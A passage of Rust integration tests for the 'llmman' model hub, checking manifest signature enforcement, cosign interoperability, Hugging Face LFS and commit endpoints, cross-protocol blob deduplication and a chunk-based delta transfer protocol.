#[tokio::test(flavor = "multi_thread")]
async fn require_signature_refuses_unsigned_manifests_and_accepts_a_trusted_client_signature() {
    let client_key = tempfile::tempdir().unwrap();
    let signer =
        llmman::hub::sign::Signer::load_or_generate(&client_key.path().join("k.pem")).unwrap();
    let pubkey = client_key.path().join("k.pub");
    std::fs::write(&pubkey, signer.public_pem()).unwrap();
    let s = start_with(|o| {
        o.trust_keys = vec![pubkey.clone()];
        o.require_signature = true;
    })
    .await;
    let cfg = s.push_blob("acme/r", b"{}").await;
    let layer = s.push_blob("acme/r", b"layer").await;
    let m = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
        "layers": [{ "mediaType": "application/octet-stream", "digest": layer, "size": 5 }],
    });
    let r = s.push_manifest("acme/r", "v1", &m).await;
    assert_eq!(r.status(), 403);
    assert_eq!(
        r.json::<Value>().await.unwrap()["errors"][0]["code"],
        "DENIED"
    );
    // sign the digest the way `cosign` or `llmman push --sign-key` does, push the .sig, then the manifest
    let digest = format!("sha256:{}", sha(&serde_json::to_vec(&m).unwrap()));
    let host = s.base.trim_start_matches("http://").to_string();
    let payload = llmman::hub::sign::payload(&format!("{host}/acme/r"), &digest);
    let sig = base64_of(&signer.sign(&payload).unwrap());
    let pl = s.push_blob("acme/r", &payload).await;
    let sm = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
        "layers": [{ "mediaType": "application/vnd.dev.cosign.simplesigning.v1+json", "digest": pl, "size": payload.len(),
                     "annotations": { "dev.cosignproject.cosign/signature": sig } }],
    });
    let r = s
        .push_manifest("acme/r", &llmman::hub::sign::signature_tag(&digest), &sm)
        .await;
    assert_eq!(
        r.status(),
        201,
        "signature artifacts are accepted before their manifest"
    );
    let r = s.push_manifest("acme/r", "v1", &m).await;
    assert_eq!(r.status(), 201, "{}", r.text().await.unwrap());
    // a signature by an untrusted key does not count
    let other =
        llmman::hub::sign::Signer::load_or_generate(&client_key.path().join("o.pem")).unwrap();
    let m2 = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
        "layers": [{ "mediaType": "application/octet-stream", "digest": layer, "size": 5 }],
        "annotations": { "x": "y" },
    });
    let d2 = format!("sha256:{}", sha(&serde_json::to_vec(&m2).unwrap()));
    let p2 = llmman::hub::sign::payload(&format!("{host}/acme/r"), &d2);
    let pl2 = s.push_blob("acme/r", &p2).await;
    let sm2 = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
        "layers": [{ "mediaType": "application/vnd.dev.cosign.simplesigning.v1+json", "digest": pl2, "size": p2.len(),
                     "annotations": { "dev.cosignproject.cosign/signature": base64_of(&other.sign(&p2).unwrap()) } }],
    });
    assert_eq!(
        s.push_manifest("acme/r", &llmman::hub::sign::signature_tag(&d2), &sm2)
            .await
            .status(),
        201
    );
    assert_eq!(s.push_manifest("acme/r", "v2", &m2).await.status(), 403);
    // a model under a signature tag would skip the scan: only cosign layers may use one
    assert_eq!(
        s.push_manifest("acme/r", &llmman::hub::sign::signature_tag(&d2), &m)
            .await
            .status(),
        400
    );
}

/// The real cosign binary verifies a signature the hub wrote.
#[tokio::test(flavor = "multi_thread")]
async fn cosign_verifies_what_the_hub_signs() {
    if std::env::var_os("LLMMAN_HUB_E2E").is_none_or(|v| v != "1") {
        eprintln!("SKIPPED cosign_verifies_what_the_hub_signs: opt-in, set LLMMAN_HUB_E2E=1 (and COSIGN=/path/to/cosign if it is not on PATH)");
        return;
    }
    let cosign = std::env::var_os("COSIGN")
        .map(std::path::PathBuf::from)
        .or_else(|| {
            std::env::var_os("PATH").and_then(|p| {
                std::env::split_paths(&p)
                    .map(|d| d.join("cosign"))
                    .find(|c| c.is_file())
            })
        });
    let Some(cosign) = cosign else {
        eprintln!("SKIPPED cosign_verifies_what_the_hub_signs: no cosign binary on PATH (set COSIGN=/path/to/cosign); this is the one check that proves interoperability with the real tool");
        return;
    };
    let s = start_with(|o| o.sign_auto = true).await;
    s.push_model("acme/c", "v1", &[("a.txt", b"x".to_vec())])
        .await;
    let keys: Value =
        s.c.get(s.url("/hub/v1/keys"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    let pub_path = s.dir.path().join("hub.pub");
    std::fs::write(
        &pub_path,
        keys["keys"][0]["public_key_pem"].as_str().unwrap(),
    )
    .unwrap();
    let host = s.base.trim_start_matches("http://").to_string();
    let out = tokio::task::spawn_blocking(move || {
        std::process::Command::new(cosign)
            .args([
                "verify",
                "--insecure-ignore-tlog=true",
                "--allow-http-registry",
                "--key",
            ])
            .arg(&pub_path)
            .arg(format!("{host}/acme/c:v1"))
            .env("COSIGN_EXPERIMENTAL", "0")
            .output()
            .unwrap()
    })
    .await
    .unwrap();
    assert!(
        out.status.success(),
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn recorded_client_requests_replay_with_the_statuses_the_client_saw() {
    let s = start().await;
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/hub_hf");
    let mut files: Vec<_> = std::fs::read_dir(&dir)
        .unwrap()
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.extension().is_some_and(|e| e == "json"))
        .collect();
    files.sort();
    assert!(files.len() >= 10);
    for f in files {
        let fx: Value = serde_json::from_slice(&std::fs::read(&f).unwrap()).unwrap();
        let method =
            reqwest::Method::from_bytes(fx["method"].as_str().unwrap().as_bytes()).unwrap();
        let mut url = s.url(fx["path"].as_str().unwrap());
        if let Some(q) = fx["query"].as_object().filter(|q| !q.is_empty()) {
            let qs: Vec<String> = q
                .iter()
                .flat_map(|(k, v)| {
                    // A recorded value is a string or a list of them.
                    let vals = v.as_array().cloned().unwrap_or_else(|| vec![v.clone()]);
                    vals.into_iter()
                        .map(|v| format!("{k}={}", v.as_str().unwrap_or("")))
                        .collect::<Vec<_>>()
                })
                .collect();
            url = format!("{url}?{}", qs.join("&"));
        }
        let mut req = s.c.request(method, &url);
        let mut text_override: Option<String> = None;
        for (k, v) in fx["headers"].as_object().unwrap() {
            if matches!(
                k.as_str(),
                "content-type" | "authorization" | "accept" | "user-agent"
            ) {
                req = req.header(k.as_str(), v.as_str().unwrap());
            }
        }
        let body = &fx["body"];
        if body["length"].as_u64().unwrap_or(0) > 0 && body["truncated"] == false {
            let mut text = body["text_prefix"].as_str().unwrap().to_string();
            // The recorded server's commit ids are not ours: name our head as the parent.
            if let Some(at) = text.find("\"parentCommit\": \"") {
                let head: Value =
                    s.c.get(s.url("/api/models/tester/up/revision/main"))
                        .send()
                        .await
                        .unwrap()
                        .json()
                        .await
                        .unwrap();
                let from = at + "\"parentCommit\": \"".len();
                text.replace_range(from..from + 40, head["sha"].as_str().unwrap());
            }
            text_override = Some(text);
        }
        if let Some(t) = text_override {
            req = req.body(t);
        }
        let r = req.send().await.unwrap();
        // The recorded server opened a pull request; this hub refuses them on purpose.
        let want = if fx["query"]["create_pr"].is_null()
            || !fx["path"].as_str().unwrap().contains("/commit/")
        {
            fx["response"]["status"].as_u64().unwrap()
        } else {
            400
        };
        let got = r.status().as_u16();
        let text = r.text().await.unwrap_or_default();
        assert_eq!(
            got as u64,
            want,
            "{}: {text}",
            f.file_name().unwrap().to_string_lossy()
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn hf_lfs_commit_resolve_tree_refs_branches_and_error_codes() {
    let s = start().await;
    let r =
        s.c.post(s.url("/api/repos/create"))
            .json(&json!({ "name": "m", "organization": "tester" }))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    assert!(r.json::<Value>().await.unwrap()["url"]
        .as_str()
        .unwrap()
        .ends_with("/tester/m"));
    let r =
        s.c.post(s.url("/api/repos/create"))
            .json(&json!({ "name": "m", "organization": "tester" }))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 409);
    assert!(
        r.json::<Value>().await.unwrap()["url"].is_string(),
        "the client reads url from a 409"
    );
    // preupload decides regular vs lfs
    let big = safetensors(7, 40_000);
    let r = s
        .c
        .post(s.url("/api/models/tester/m/preupload/main"))
        .json(&json!({ "files": [ { "path": "w.safetensors", "size": big.len(), "sample": "" }, { "path": "README.md", "size": 12, "sample": "" } ] }))
        .send()
        .await
        .unwrap();
    let pre: Value = r.json().await.unwrap();
    assert_eq!(pre["files"][0]["uploadMode"], "lfs");
    assert_eq!(pre["files"][1]["uploadMode"], "regular");
    assert_eq!(pre["files"][1]["shouldIgnore"], false);
    // LFS batch, PUT, verify
    let oid = sha(&big);
    let r = s
        .c
        .post(s.url("/tester/m.git/info/lfs/objects/batch"))
        .header("accept", "application/vnd.git-lfs+json")
        .json(&json!({ "operation": "upload", "transfers": ["basic", "multipart"], "objects": [ { "oid": oid, "size": big.len() } ], "hash_algo": "sha256", "ref": { "name": "main" } }))
        .send()
        .await
        .unwrap();
    let batch: Value = r.json().await.unwrap();
    let up = &batch["objects"][0]["actions"]["upload"];
    let href = up["href"].as_str().unwrap();
    assert!(
        up["header"]["chunk_size"].is_null(),
        "a small file is a single PUT"
    );
    // a PUT with the wrong content is refused and stores nothing
    let r = s.c.put(href).body(vec![1u8; 10]).send().await.unwrap();
    assert_eq!(r.status(), 400);
    let r = s.c.put(href).body(big.clone()).send().await.unwrap();
    assert_eq!(r.status(), 200);
    let r =
        s.c.post(
            batch["objects"][0]["actions"]["verify"]["href"]
                .as_str()
                .unwrap(),
        )
        .json(&json!({ "oid": oid, "size": big.len() }))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 200);
    // a tampered URL is refused
    let r =
        s.c.put(href.replace("sig=", "sig=x"))
            .body(big.clone())
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 403);
    // the already-stored object has no actions the second time
    let r = s
        .c
        .post(s.url("/tester/m.git/info/lfs/objects/batch"))
        .json(&json!({ "operation": "upload", "objects": [ { "oid": oid, "size": big.len() } ] }))
        .send()
        .await
        .unwrap();
    assert!(r.json::<Value>().await.unwrap()["objects"][0]["actions"].is_null());
    // commit: lfsFile, an inline file and a nested path
    let ndjson = format!(
        "{}\n{}\n{}\n{}\n",
        json!({ "key": "header", "value": { "summary": "add weights", "description": "" } }),
        json!({ "key": "lfsFile", "value": { "path": "w.safetensors", "algo": "sha256", "oid": oid, "size": big.len() } }),
        json!({ "key": "file", "value": { "content": base64_of(b"# readme\n"), "path": "README.md", "encoding": "base64" } }),
        json!({ "key": "file", "value": { "content": base64_of(b"{}"), "path": "sub/dir/cfg.json", "encoding": "base64" } }),
    );
    let r =
        s.c.post(s.url("/api/models/tester/m/commit/main"))
            .header("content-type", "application/x-ndjson")
            .body(ndjson)
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    let commit: Value = r.json().await.unwrap();
    let sha1 = commit["commitOid"].as_str().unwrap().to_string();
    assert_eq!(sha1.len(), 40);
    assert!(commit["commitUrl"].as_str().unwrap().contains("/commit/"));
    // an lfsFile whose object was never uploaded is refused
    let ghost = format!(
        "{}\n{}\n",
        json!({ "key": "header", "value": { "summary": "x" } }),
        json!({ "key": "lfsFile", "value": { "path": "g.bin", "algo": "sha256", "oid": sha(b"ghost"), "size": 5 } })
    );
    let r =
        s.c.post(s.url("/api/models/tester/m/commit/main"))
            .header("content-type", "application/x-ndjson")
            .body(ghost)
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 400);
    // resolve: headers the client requires, Range, HEAD
    let r =
        s.c.head(s.url("/tester/m/resolve/main/w.safetensors"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(r.headers()["x-repo-commit"], sha1.as_str());
    assert_eq!(r.headers()["etag"], format!("\"{oid}\"").as_str());
    assert_eq!(r.headers()["x-linked-etag"], format!("\"{oid}\"").as_str());
    assert_eq!(r.headers()["x-linked-size"], big.len().to_string().as_str());
    assert_eq!(
        r.headers()["content-length"],
        big.len().to_string().as_str()
    );
    let r =
        s.c.get(s.url(&format!("/tester/m/resolve/{sha1}/w.safetensors")))
            .header("range", "bytes=100-199")
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 206);
    assert_eq!(
        r.headers()["content-range"],
        format!("bytes 100-199/{}", big.len()).as_str()
    );
    assert_eq!(r.bytes().await.unwrap().as_ref(), &big[100..200]);
    let r =
        s.c.get(s.url("/tester/m/resolve/main/README.md"))
            .send()
            .await
            .unwrap();
    assert_eq!(
        r.headers()["etag"],
        "\"1a4c2c5b0e8f6a8b3cc4a7d6c9ab1bb6c7a8c1f5\""
            .replace(
                "1a4c2c5b0e8f6a8b3cc4a7d6c9ab1bb6c7a8c1f5",
                &git_oid(b"# readme\n")
            )
            .as_str()
    );
    assert_eq!(r.text().await.unwrap(), "# readme\n");
    // error codes the client keys off
    for (url, code) in [
        ("/tester/m/resolve/main/nope.txt", "EntryNotFound"),
        ("/tester/m/resolve/nobranch/README.md", "RevisionNotFound"),
        ("/nobody/none/resolve/main/README.md", "RepoNotFound"),
        ("/api/models/nobody/none", "RepoNotFound"),
        ("/api/models/tester/m/revision/zzz", "RevisionNotFound"),
    ] {
        let r = s.c.get(s.url(url)).send().await.unwrap();
        assert_eq!(r.status(), 404, "{url}");
        assert_eq!(r.headers()["x-error-code"], code, "{url}");
        assert!(r.json::<Value>().await.unwrap()["error"].is_string());
    }
    // tree: recursive, pagination by Link, nested paths
    let r =
        s.c.get(s.url("/api/models/tester/m/tree/main?recursive=true&expand=false&limit=2"))
            .send()
            .await
            .unwrap();
    let link = r.headers()["link"].to_str().unwrap().to_string();
    assert!(
        link.starts_with("<http://127.0.0.1:") && link.ends_with("rel=\"next\""),
        "{link}"
    );
    let page1: Value = r.json().await.unwrap();
    assert_eq!(page1.as_array().unwrap().len(), 2);
    let next = link
        .trim_start_matches('<')
        .split(">;")
        .next()
        .unwrap()
        .to_string();
    let page2: Value = s.c.get(&next).send().await.unwrap().json().await.unwrap();
    assert!(!page2.as_array().unwrap().is_empty());
    let all: Value =
        s.c.get(s.url("/api/models/tester/m/tree/main?recursive=true&expand=false"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    let entries = all.as_array().unwrap();
    let w = entries
        .iter()
        .find(|e| e["path"] == "w.safetensors")
        .unwrap();
    assert_eq!(w["type"], "file");
    assert_eq!(w["lfs"]["oid"], oid.as_str());
    assert!(w["lfs"]["pointerSize"].as_u64().unwrap() > 100);
    assert_eq!(w["oid"].as_str().unwrap().len(), 40);
    assert!(entries
        .iter()
        .any(|e| e["path"] == "sub/dir" && e["type"] == "directory"));
    let sub: Value =
        s.c.get(s.url("/api/models/tester/m/tree/main/sub%2Fdir"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    assert_eq!(sub[0]["path"], "sub/dir/cfg.json");
    let r =
        s.c.get(s.url("/api/models/tester/m/tree/main/nodir"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.headers()["x-error-code"], "EntryNotFound");
    // model info with blobs and securityStatus, refs, branches and tags
    let info: Value =
        s.c.get(s.url("/api/models/tester/m?blobs=true&securityStatus=true"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    assert_eq!(info["sha"], sha1.as_str());
    let sib = info["siblings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|x| x["rfilename"] == "w.safetensors")
        .unwrap();
    assert_eq!(sib["lfs"]["sha256"], oid.as_str());
    assert!(info["securityRepoStatus"]["scansDone"].is_boolean());
    assert_eq!(info["safetensors"]["total"], 40_000);
    assert_eq!(
        s.c.post(s.url("/api/models/tester/m/branch/dev"))
            .json(&json!({}))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    assert_eq!(
        s.c.post(s.url("/api/models/tester/m/branch/dev"))
            .json(&json!({}))
            .send()
            .await
            .unwrap()
            .status(),
        409
    );
    assert_eq!(
        s.c.post(s.url("/api/models/tester/m/tag/main"))
            .json(&json!({ "tag": "v1" }))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    let refs: Value =
        s.c.get(s.url("/api/models/tester/m/refs"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    let names = |k: &str| -> Vec<String> {
        refs[k]
            .as_array()
            .unwrap()
            .iter()
            .map(|b| b["name"].as_str().unwrap().to_string())
            .collect()
    };
    assert_eq!(names("branches"), ["dev", "main"]);
    assert_eq!(names("tags"), ["v1"]);
    assert!(refs["converts"].is_array());
    assert_eq!(
        s.c.get(s.url("/api/models/tester/m/revision/v1"))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    assert_eq!(
        s.c.delete(s.url("/api/models/tester/m/branch/dev"))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    assert_eq!(
        s.c.delete(s.url("/api/models/tester/m/tag/v1"))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    // delete a file; move the repo; delete it
    let del = format!(
        "{}\n{}\n",
        json!({ "key": "header", "value": { "summary": "rm" } }),
        json!({ "key": "deletedFile", "value": { "path": "README.md" } })
    );
    assert_eq!(
        s.c.post(s.url("/api/models/tester/m/commit/main"))
            .header("content-type", "application/x-ndjson")
            .body(del)
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    assert_eq!(
        s.c.get(s.url("/tester/m/resolve/main/README.md"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    let r =
        s.c.post(s.url("/api/repos/move"))
            .json(&json!({ "fromRepo": "tester/m", "toRepo": "tester/m2", "type": "model" }))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(
        s.c.get(s.url("/tester/m2/resolve/main/w.safetensors"))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    assert_eq!(
        s.c.get(s.url("/api/models/tester/m"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    let r =
        s.c.delete(s.url("/api/repos/delete"))
            .json(&json!({ "name": "m2", "organization": "tester", "type": "model" }))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(
        s.c.get(s.url("/api/models/tester/m2"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    // validate-yaml answers JSON; datasets are refused clearly
    assert!(s
        .c
        .post(s.url("/api/validate-yaml"))
        .json(&json!({ "content": "x", "repoType": "model" }))
        .send()
        .await
        .unwrap()
        .json::<Value>()
        .await
        .is_ok());
    let r =
        s.c.post(s.url("/api/repos/create"))
            .json(&json!({ "name": "d", "organization": "tester", "type": "dataset" }))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 400);
}

/// Parts may arrive in any order, concurrently with the one that unblocks them.
#[tokio::test(flavor = "multi_thread")]
async fn hf_multipart_lfs_upload_accepts_parts_in_any_order_and_rejects_a_wrong_length() {
    let s = start().await;
    let r =
        s.c.post(s.url("/api/repos/create"))
            .json(&json!({ "name": "m", "organization": "tester" }))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    let big = prng(7, (100 << 20) + 1);
    let oid = sha(&big);
    let batch: Value = s
        .c
        .post(s.url("/tester/m.git/info/lfs/objects/batch"))
        .json(&json!({ "operation": "upload", "transfers": ["multipart"], "objects": [ { "oid": oid, "size": big.len() } ] }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let up = &batch["objects"][0]["actions"]["upload"];
    let chunk: usize = up["header"]["chunk_size"]
        .as_str()
        .unwrap()
        .parse()
        .unwrap();
    let part = |n: usize| &big[(n - 1) * chunk..(n * chunk).min(big.len())];
    let put = |n: usize, body: Vec<u8>| {
        let url = up["header"][format!("{n:05}")]
            .as_str()
            .unwrap()
            .to_string();
        let c = s.c.clone();
        async move { c.put(url).body(body).send().await.unwrap() }
    };
    // a part of the wrong length is refused and can be sent again
    assert_eq!(put(2, part(2)[..10].to_vec()).await.status(), 400);
    let parts = big.len().div_ceil(chunk);
    // later parts first: they wait until the parts before them have landed
    for n in [3, 2, 1].into_iter().chain(4..=parts) {
        let r = put(n, part(n).to_vec()).await;
        assert_eq!(r.status(), 200, "part {n}");
    }
    let r = s.c.post(up["href"].as_str().unwrap()).send().await.unwrap();
    assert_eq!(r.status(), 200, "{}", r.text().await.unwrap());
    let r =
        s.c.get(s.url(&format!("/v2/tester/m/blobs/sha256:{oid}")))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(sha(&r.bytes().await.unwrap()), oid);
}

fn git_oid(data: &[u8]) -> String {
    llmman::hub::hf_store::git_oid_of_bytes(data)
}

#[tokio::test(flavor = "multi_thread")]
async fn the_same_bytes_are_stored_once_whichever_protocol_wrote_them() {
    let s = start().await;
    let weights = safetensors(11, 30_000);
    // OCI first
    s.push_model(
        "owner/shared",
        "oci",
        &[
            ("model.safetensors", weights.clone()),
            ("config.json", b"{\"n\":1}".to_vec()),
        ],
    )
    .await;
    // browsable as a Hugging Face repo, byte-equal
    let tree: Value =
        s.c.get(s.url("/api/models/owner/shared/tree/oci?recursive=true"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    let paths: Vec<&str> = tree
        .as_array()
        .unwrap()
        .iter()
        .map(|e| e["path"].as_str().unwrap())
        .collect();
    assert_eq!(paths, ["config.json", "model.safetensors"]);
    let got =
        s.c.get(s.url("/owner/shared/resolve/oci/model.safetensors"))
            .send()
            .await
            .unwrap()
            .bytes()
            .await
            .unwrap();
    assert_eq!(got.as_ref(), weights.as_slice());
    // HF upload of the same file: LFS batch says it is already there
    let oid = sha(&weights);
    s.c.post(s.url("/api/repos/create"))
        .json(&json!({ "name": "other", "organization": "owner" }))
        .send()
        .await
        .unwrap();
    let r = s
        .c
        .post(s.url("/owner/other.git/info/lfs/objects/batch"))
        .json(
            &json!({ "operation": "upload", "objects": [ { "oid": oid, "size": weights.len() } ] }),
        )
        .send()
        .await
        .unwrap();
    assert!(
        r.json::<Value>().await.unwrap()["objects"][0]["actions"].is_null(),
        "already stored: no upload offered"
    );
    let ndjson = format!(
        "{}\n{}\n",
        json!({ "key": "header", "value": { "summary": "reuse" } }),
        json!({ "key": "lfsFile", "value": { "path": "model.safetensors", "algo": "sha256", "oid": oid, "size": weights.len() } })
    );
    let r =
        s.c.post(s.url("/api/models/owner/other/commit/main"))
            .header("content-type", "application/x-ndjson")
            .body(ndjson)
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200, "{}", r.text().await.unwrap());
    let blobs = std::fs::read_dir(s.dir.path().join("blobs/sha256"))
        .unwrap()
        .count();
    assert!(std::fs::metadata(s.dir.path().join("blobs/sha256").join(&oid)).is_ok());
    // HF upload, then OCI pull: a valid ModelPack manifest with the same layer digest
    let m =
        s.c.get(s.url("/v2/owner/other/manifests/main"))
            .send()
            .await
            .unwrap();
    assert_eq!(m.status(), 200);
    let manifest: llmman::storage::oci::Manifest =
        serde_json::from_slice(&m.bytes().await.unwrap()).unwrap();
    assert_eq!(
        manifest.artifact_type.as_deref(),
        Some("application/vnd.cncf.model.manifest.v1+json")
    );
    assert_eq!(
        manifest.config.media_type,
        "application/vnd.cncf.model.config.v1+json"
    );
    let layer = manifest
        .layers
        .iter()
        .find(|l| l.digest == format!("sha256:{oid}"))
        .unwrap();
    assert_eq!(layer.media_type, "application/vnd.cncf.model.weight.v1.raw");
    let ann = layer.annotations.as_ref().unwrap();
    assert_eq!(ann["org.cncf.model.filepath"], "model.safetensors");
    assert_eq!(ann["org.opencontainers.image.title"], "model.safetensors");
    let blob =
        s.c.get(s.url(&format!("/v2/owner/other/blobs/sha256:{oid}")))
            .send()
            .await
            .unwrap()
            .bytes()
            .await
            .unwrap();
    assert_eq!(blob.as_ref(), weights.as_slice());
    // llmman's own store code reads the directory the hub wrote, with no conversion
    let store = llmman::storage::OciStore::open(s.dir.path()).unwrap();
    let found = store.find("hub.local/owner/other:main").unwrap();
    let mf = store.read_manifest(&found.digest).unwrap();
    assert_eq!(mf.layers.len(), manifest.layers.len());
    assert!(blobs >= 4);
    let listed: Vec<String> = store
        .list()
        .unwrap()
        .into_iter()
        .map(|i| i.reference)
        .collect();
    assert!(
        listed.iter().any(|r| r == "hub.local/owner/shared:oci"),
        "{listed:?}"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn a_store_llmman_wrote_is_served_without_conversion() {
    let dir = tempfile::tempdir().unwrap();
    let bytes = safetensors(5, 8000);
    {
        let store = llmman::storage::OciStore::open(dir.path()).unwrap();
        let src = tempfile::tempdir().unwrap();
        std::fs::write(src.path().join("model.safetensors"), &bytes).unwrap();
        std::fs::write(src.path().join("config.json"), b"{\"a\":1}").unwrap();
        store
            .build(
                src.path(),
                "docker.io/ai/demo:v1",
                &Default::default(),
                true,
            )
            .unwrap();
    }
    let s = start_in(dir, |_| {}, Limits::default(), None).await;
    let r =
        s.c.get(s.url("/v2/docker.io/ai/demo/tags/list"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200, "{}", r.text().await.unwrap());
    let m =
        s.c.get(s.url("/v2/docker.io/ai/demo/manifests/v1"))
            .send()
            .await
            .unwrap();
    assert_eq!(m.status(), 200);
    let manifest: Value = m.json().await.unwrap();
    assert!(manifest["layers"].as_array().unwrap().len() >= 2);
    // the hub's sidecar sits beside the store; llmman still lists it
    assert!(s.dir.path().join("hub/VERSION").exists());
    let store = llmman::storage::OciStore::open(s.dir.path()).unwrap();
    assert!(store.find("docker.io/ai/demo:v1").is_ok());
}

fn build_image(store_dir: &Path, reference: &str, files: &[(&str, &[u8])]) {
    let store = llmman::storage::OciStore::open(store_dir).unwrap();
    let src = tempfile::tempdir().unwrap();
    for (n, d) in files {
        std::fs::write(src.path().join(n), d).unwrap();
    }
    store
        .build(src.path(), reference, &Default::default(), true)
        .unwrap();
}

#[tokio::test(flavor = "multi_thread")]
async fn the_chunk_protocol_sends_and_fetches_only_what_the_other_side_lacks() {
    let s = start().await;
    let authority = s.base.trim_start_matches("http://").to_string();
    let reference = |tag: &str| format!("{authority}/team/model:{tag}");
    let base = safetensors(21, 3_000_000);
    let local = tempfile::tempdir().unwrap();
    let opts = llmman::hub::client::ClientOpts {
        concurrency: 4,
        ..Default::default()
    };
    build_image(
        local.path(),
        &reference("v1"),
        &[("model.safetensors", &base), ("config.json", b"{\"v\":1}")],
    );
    let first = llmman::hub::client::push(local.path(), &reference("v1"), &opts)
        .await
        .unwrap();
    assert!(first.used_hub_protocol);
    assert!(
        first.bytes_transferred > 3_000_000,
        "{}",
        first.bytes_transferred
    );
    // an edited copy: a few bytes changed in the middle
    let mut edited = base.clone();
    for b in &mut edited[1_500_000..1_500_064] {
        *b ^= 0xA5;
    }
    build_image(
        local.path(),
        &reference("v2"),
        &[
            ("model.safetensors", &edited),
            ("config.json", b"{\"v\":2}"),
        ],
    );
    let second = llmman::hub::client::push(local.path(), &reference("v2"), &opts)
        .await
        .unwrap();
    assert!(second.used_hub_protocol);
    assert!(
        second.bytes_transferred < 200_000,
        "the second push sent {} bytes of a {} byte model",
        second.bytes_transferred,
        edited.len()
    );
    assert!(
        second.chunks_skipped * 10 > second.chunks_total * 9,
        "{second:?}"
    );
    let blob =
        s.c.get(s.url(&format!("/v2/team/model/blobs/sha256:{}", sha(&edited))))
            .send()
            .await
            .unwrap()
            .bytes()
            .await
            .unwrap();
    assert_eq!(
        blob.as_ref(),
        edited.as_slice(),
        "the assembled blob is byte-exact"
    );
    // a stock OCI client sees both tags
    assert_eq!(
        s.c.get(s.url("/v2/team/model/manifests/v2"))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    // pull v1 into an empty store, then v2 into the same store: the second moves only the difference
    let dest = tempfile::tempdir().unwrap();
    let p1 = llmman::hub::client::pull(dest.path(), &reference("v1"), &opts)
        .await
        .unwrap();
    assert!(p1.bytes_transferred > 3_000_000);
    let p2 = llmman::hub::client::pull(dest.path(), &reference("v2"), &opts)
        .await
        .unwrap();
    assert!(p2.bytes_transferred < 200_000, "{p2:?}");
    assert_eq!(
        std::fs::read(dest.path().join("blobs/sha256").join(sha(&edited))).unwrap(),
        edited
    );
    let st = llmman::storage::OciStore::open(dest.path()).unwrap();
    assert!(st.find(&reference("v2")).is_ok());
    // raw protocol checks: a recipe naming a missing chunk is a 409 listing it; a lying chunk is refused
    let c = llmman::hub::chunker::ChunkId::of(b"nobody has this");
    let r =
        s.c.post(s.url("/hub/v1/chunks/missing?repo=team/model"))
            .json(&json!({ "ids": [c.to_hex()] }))
            .send()
            .await
            .unwrap();
    assert_eq!(
        r.json::<Value>().await.unwrap()["missing"][0],
        c.to_hex().as_str()
    );
    let r =
        s.c.put(s.url(&format!("/hub/v1/chunks/{}?repo=team/model", c.to_hex())))
            .body("different bytes")
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 400);
    let caps: Value =
        s.c.get(s.url("/hub/v1"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    assert_eq!(caps["protocol"], "llmman-hub");
    assert_eq!(caps["chunker"]["id"], llmman::hub::chunker::CHUNKER_ID);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_server_without_the_protocol_gets_plain_oci() {
    // The client asks GET /hub/v1 first; an answer that is not the protocol's means plain OCI.
    let app = axum::Router::new().route(
        "/hub/v1",
        axum::routing::get(|| async { axum::http::StatusCode::NOT_FOUND }),
    );
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
